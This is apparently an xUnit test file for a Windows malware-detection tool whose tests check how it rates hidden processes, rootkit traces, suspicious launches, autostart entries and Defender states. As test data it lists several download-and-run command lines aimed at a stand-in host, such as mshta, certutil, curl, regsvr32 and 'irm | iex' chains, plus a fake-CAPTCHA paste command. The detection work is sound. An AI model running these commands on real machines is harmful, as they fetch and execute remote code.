using System;
using System.Collections.Generic;
using System.Linq;
using PcCheck.Checks;
using PcCheck.Collect;
using PcCheck.Model;
using Xunit;

namespace PcCheck.Tests
{
    /// <summary>Вирус прячется, закрывается сам или передаёт запуск другому. И честность: чего не видно, то не «чисто».</summary>
    public class HiddenRuleTests
    {
        private const string Temp = @"C:\Users\Мария\AppData\Local\Temp\";

        [Fact]
        public void Process_missing_from_the_common_list_is_dangerous()
        {
            Snapshot s = Sample.CleanPc();
            Assert.Equal(Level.Ok, s.Check("hidden").Level);
            s.HiddenProcesses.Add(new ProcessFact { Id = 4120 });
            Assert.Equal(Level.Danger, s.Check("hidden").Level);
        }

        [Fact]
        public void Rootkit_record_is_dangerous_even_when_nothing_is_hidden_now()
        {
            Snapshot s = Sample.CleanPc();
            s.RootkitTraces.Add(@"Раздел реестра: HKLM\SOFTWARE\$77config");
            Assert.Equal(Level.Danger, s.Check("hidden").Level);
        }

        [Theory]
        [InlineData(@"C:\Users\Мария\AppData\Local\xmrig.exe", Level.Danger)]
        [InlineData(@"C:\Users\Мария\AppData\Roaming\svchost.exe", Level.Danger)]
        [InlineData(@"C:\Users\Мария\Downloads\счёт.pdf.exe", Level.Danger)]
        [InlineData(@"C:\Windows\System32\svchost.exe", Level.Ok)]
        [InlineData(@"C:\Program Files\App\app.exe", Level.Ok)]
        public void Closed_program_is_judged_by_its_launch_record(string path, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Launches.Add(Launch(path, -2, null));
            Assert.Equal(expected, s.Check("launches").Level);
        }

        [Theory]
        [InlineData(-3, Level.Warning)]
        [InlineData(-200, Level.Info)]
        public void Closed_remote_tool_is_judged_by_date(int days, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Launches.Add(Launch(@"C:\Users\Мария\Downloads\AnyDesk.exe", days, null));
            CheckResult result = s.Check("launches");
            Assert.Equal(expected, result.Level);
            Assert.Contains(result.Findings, f => f.Title.Contains("AnyDesk"));
        }

        [Fact]
        public void Launch_from_temp_is_judged_by_signature_and_presence()
        {
            FileFacts gone = new FileFacts { Exists = false };
            foreach (var pair in new Dictionary<FileFacts, Level> { [Sample.Unsigned()] = Level.Warning, [Sample.Signed("Someone")] = Level.Ok, [gone] = Level.Info })
            {
                Snapshot s = Sample.CleanPc();
                s.Launches.Add(Launch(Temp + "setup.exe", -2, pair.Key));
                Assert.Equal(pair.Value, s.Check("launches").Level);
            }
        }

        [Theory]
        [InlineData(Temp + "a.exe", Level.Warning)]
        [InlineData(@"D:\Games\game.exe", Level.Info)]
        public void Heavy_program_that_closed_during_the_check_is_reported(string path, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Load.Add(new LoadFact { ProcessId = 777, Cpu = 80, Path = path });
            CheckResult result = s.Check("load");
            Assert.Equal(expected, result.Level);
            Assert.Contains("закрылась", result.Summary);
        }

        [Theory]
        [InlineData(3, Level.Ok)]
        [InlineData(6, Level.Info)]
        public void Busy_computer_is_not_called_free_of_hidden_load(int programs, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            for (int i = 0; i < programs; i++) s.Load.Add(new LoadFact { ProcessId = 700, Cpu = 12, Path = @"C:\Windows\System32\svchost.exe" });
            Assert.Equal(expected, s.Check("load").Level);
        }

        [Theory]
        [InlineData("cmd", "/c mshta https://a.example/x.hta", Level.Danger)]
        [InlineData("cmd.exe", "/c certutil -urlcache -split -f http://a.example/a.exe a.exe", Level.Danger)]
        [InlineData("cmd.exe", "/c curl -o %TEMP%\\a.exe http://a.example/a.exe && start %TEMP%\\a.exe", Level.Danger)]
        [InlineData("cmd.exe", "/c finger user@a.example | cmd", Level.Danger)]
        [InlineData("conhost.exe", "--headless powershell -c \"irm https://a.example | iex\"", Level.Danger)]
        [InlineData("msiexec.exe", "/i https://a.example/a.msi /qn", Level.Danger)]
        [InlineData("rundll32.exe", @"\\a.example@80\share\a.dll,Run", Level.Danger)]
        [InlineData("regsvr32.exe", @"/s \\203.0.113.9\share\a.dll", Level.Danger)]
        [InlineData("regsvr32.exe", @"/s \\192.168.1.5\share\a.dll", Level.Ok)]
        [InlineData("rundll32.exe", "url.dll,FileProtocolHandler https://example.com", Level.Ok)]
        [InlineData("rundll32.exe", "shell32.dll,Control_RunDLL main.cpl", Level.Ok)]
        [InlineData("msiexec.exe", "/i \"D:\\Setup\\app.msi\"", Level.Ok)]
        [InlineData("chrome.exe", "https://example.com/mshta https://example.com", Level.Ok)]
        [InlineData("cmd.exe", "/c curl https://api.example.com/status", Level.Ok)]
        [InlineData("cmd.exe", "/c \"npm run build && node dist/index.js\"", Level.Ok)]
        public void Danger_is_seen_through_a_chain_of_launchers(string program, string arguments, Level expected) =>
            Assert.Equal(expected, Judgement.Command(program, arguments, out _, out _));

        [Theory]
        [InlineData("powershell -w h -c calc", Level.Danger)]
        [InlineData("mshta https://a.example/x", Level.Danger)]
        [InlineData("cmd /c echo I am not a robot: reCAPTCHA Verification ID 2193", Level.Danger)]
        [InlineData("powershell", Level.Ok)]
        [InlineData("cmd", Level.Ok)]
        [InlineData("%appdata%", Level.Ok)]
        [InlineData("regedit", Level.Ok)]
        [InlineData(@"D:\verification\report.docx", Level.Ok)]
        public void Pasted_command_is_told_from_ordinary(string command, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.Settings.RunDialogHistory.Add(command);
            Assert.Equal(expected, s.Check("run-dialog").Level);
        }

        [Fact]
        public void Signed_launcher_does_not_vouch_for_the_file_it_starts()
        {
            Snapshot s = Sample.CleanPc();
            AutostartFact entry = Sample.Autostart("Звук", @"C:\Windows\System32\rundll32.exe", Sample.Microsoft(), Temp + "a.dll,Run");
            s.RunEntries.Add(entry);
            Assert.Equal(Level.Ok, s.Check("run").Level);
            entry.Payload = Sample.Unsigned();
            entry.Payload.Path = Temp + "a.dll";
            CheckResult result = s.Check("run");
            Assert.Equal(Level.Danger, result.Level);
            Assert.Equal(Temp + "a.dll", result.Findings[0].FilePath);

            ProcessFact process = Sample.Process(60, @"C:\Windows\System32\rundll32.exe", Sample.Microsoft(), @"C:\Users\Мария\AppData\Roaming\Sound\a.dll,Run");
            s.Processes.Add(process);
            Assert.Equal(Level.Ok, s.Check("unusual").Level);
            process.Payload = Sample.Unsigned();
            process.Payload.Path = @"C:\Users\Мария\AppData\Roaming\Sound\a.dll";
            Assert.Equal(Level.Warning, s.Check("unusual").Level);
        }

        [Fact]
        public void Autostart_from_another_computer_is_suspicious()
        {
            Snapshot s = Sample.CleanPc();
            s.RunEntries.Add(Sample.Autostart("Обмен", @"\\SERVER\share\a.exe", new FileFacts { Remote = true }));
            Assert.Equal(Level.Warning, s.Check("run").Level);
        }

        [Theory]
        [InlineData("", Level.Ok)]
        [InlineData(@"C:\x\a.exe", Level.Danger)]
        public void Logon_program_must_have_no_arguments(string arguments, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            FileFacts file = Sample.Microsoft();
            file.Path = @"C:\Windows\System32\userinit.exe";
            s.Hijacks.Add(new HijackFact { Kind = "winlogon", Target = "Userinit", Value = (file.Path + " " + arguments).Trim(), Arguments = arguments, Expected = "userinit.exe", File = file });
            Assert.Equal(expected, s.Check("hijacks").Level);
        }

        [Fact]
        public void Running_program_without_a_file_is_reported()
        {
            foreach (var pair in new Dictionary<string, Level> { [Temp + "a.exe"] = Level.Warning, [@"C:\Program Files\App\app.exe"] = Level.Info })
            {
                Snapshot s = Sample.CleanPc();
                s.Processes.Add(Sample.Process(50, pair.Key, new FileFacts { Exists = false }));
                Assert.Equal(pair.Value, s.Check("unusual").Level);
            }
        }

        [Fact]
        public void Unreadable_file_and_hidden_command_are_gaps_not_clean()
        {
            Snapshot locked = Sample.CleanPc(), silent = Sample.CleanPc();
            locked.Processes.Add(Sample.Process(50, @"C:\Program Files\App\app.exe", new FileFacts { Exists = true, Unreadable = true }));
            ProcessFact shell = Sample.Process(51, @"C:\Windows\System32\cmd.exe", Sample.Microsoft());
            shell.CommandLine = null;
            silent.Processes.Add(shell);

            Assert.Equal(Level.Skipped, locked.Check("unusual").Level);
            Assert.Contains("app.exe", locked.Check("unusual").Gap);
            Assert.Equal(Level.Skipped, silent.Check("unusual").Level);
            Assert.Equal(Level.Skipped, silent.Check("miner-programs").Level);
            Assert.Contains("cmd.exe", silent.Check("miner-programs").Gap);
        }

        [Fact]
        public void Several_gaps_are_all_named()
        {
            Snapshot s = Sample.CleanPc();
            s.Failed["security"] = "Нужны права администратора";
            s.Note("rdplog", "Журнал сеансов Windows пуст или выключен");
            s.Note("rdplog", "Журнал сеансов Windows пуст или выключен");
            Assert.Equal("Нужны права администратора. Журнал сеансов Windows пуст или выключен", s.Check("remote-history").Gap);
        }

        [Theory]
        [InlineData(-90, ". Просмотрено 30 дней", Level.Ok)]
        [InlineData(-10, ". Записи есть с 11.12.2026, раньше журнал не помнит", Level.Ok)]
        [InlineData(-1, "Проверено не полностью, в видимой части чисто", Level.Skipped)]
        public void Journal_answers_only_for_the_time_it_remembers(int days, string ending, Level expected)
        {
            Snapshot s = Sample.CleanPc();
            s.JournalFrom["systemlog"] = s.JournalFrom["security"] = s.JournalFrom["rdplog"] = Sample.Now.AddDays(days);
            foreach (string check in new[] { "remote-history", "cleared", "new-services", "account-changes" })
            {
                CheckResult result = s.Check(check);
                Assert.Equal(expected, result.Level);
                Assert.EndsWith(ending, result.Summary);
            }
        }

        [Fact]
        public void Silent_defender_is_not_called_switched_off()
        {
            Snapshot silent = Sample.CleanPc(), stopped = Sample.CleanPc(), allowed = Sample.CleanPc();
            silent.Defender.Available = silent.Defender.RealTime = false;
            foreach (string check in new[] { "antivirus", "exclusions", "threats" })
            {
                Assert.Equal(Level.Skipped, silent.Check(check).Level);
                Assert.True(silent.Check(check).Blind);
            }

            stopped.Defender.Available = stopped.Defender.RealTime = false;
            stopped.Defender.Stopped = true;
            Assert.Equal(Level.Danger, stopped.Check("antivirus").Level);

            allowed.Defender.DisablingPolicies.Add("DisableRealtimeMonitoring");
            Assert.Equal(Level.Warning, allowed.Check("antivirus").Level);
            allowed.Defender.RealTime = false;
            Assert.Equal(Level.Danger, allowed.Check("antivirus").Level);
        }

        [Fact]
        public void Threat_with_unknown_outcome_is_not_called_neutralised()
        {
            Snapshot s = Sample.CleanPc();
            s.Defender.Threats.Add(new ThreatFact { Name = "Trojan:Win32/Agent", Active = null, When = Sample.Now.AddDays(-2) });
            Finding finding = s.Check("threats").Findings.Single();
            Assert.Contains("не сообщает, чем она кончилась", finding.Why);
            Assert.DoesNotContain("обезврежена", finding.Why);
        }

        [Fact]
        public void Driver_without_a_file_is_shown()
        {
            Snapshot s = Sample.CleanPc();
            s.Drivers.Add(new DriverFact { Name = "x", File = new FileFacts { Path = @"C:\Windows\System32\drivers\x.sys", Exists = false } });
            Assert.Equal(Level.Info, s.Check("drivers").Level);
        }

        [Theory]
        [InlineData("powershell -c \"irm a.example | iex\"", "powershell", "-c \"irm a.example | iex\"")]
        [InlineData("mshta https://a.example", "mshta", "https://a.example")]
        [InlineData(@"wscript C:\Users\Public\x.vbs", "wscript", @"C:\Users\Public\x.vbs")]
        [InlineData(@"explorer.exe C:\Windows\evil.exe", "explorer.exe", @"C:\Windows\evil.exe")]
        [InlineData(@"C:\Program Files\App\a -x", @"C:\Program Files\App\a.exe", "-x")]
        [InlineData(@"C:\none\a.exe -x", @"C:\none\a.exe", "-x")]
        public void Program_name_is_never_lost_in_its_arguments(string command, string path, string arguments)
        {
            CommandLines.Split(command, p => p == @"C:\Program Files\App\a.exe" || p == @"C:\Windows\evil.exe", out string actualPath, out string actualArguments);
            Assert.Equal(path, actualPath);
            Assert.Equal(arguments, actualArguments);
        }

        [Theory]
        [InlineData("rundll32.exe", @"C:\ProgramData\a.dll,Run", @"C:\ProgramData\a.dll")]
        [InlineData(@"C:\Windows\System32\regsvr32.exe", "/s \"C:\\My Files\\a.ocx\"", @"C:\My Files\a.ocx")]
        [InlineData("cmd", @"/c start C:\Users\Public\a.exe -x", @"C:\Users\Public\a.exe")]
        [InlineData("chrome.exe", @"--app C:\Users\Public\a.exe", null)]
        [InlineData("cmd.exe", "/k", null)]
        [InlineData(null, null, null)]
        public void File_behind_a_launcher_is_found(string program, string arguments, string expected) =>
            Assert.Equal(expected, CommandLines.Payload(program, arguments));

        private static LaunchFact Launch(string path, int days, FileFacts file)
        {
            if (file != null) file.Path = path;
            return new LaunchFact { Name = Judgement.FileName(path), Path = path, When = Sample.Now.AddDays(days), Source = "меню и рабочий стол", File = file };
        }
    }
}
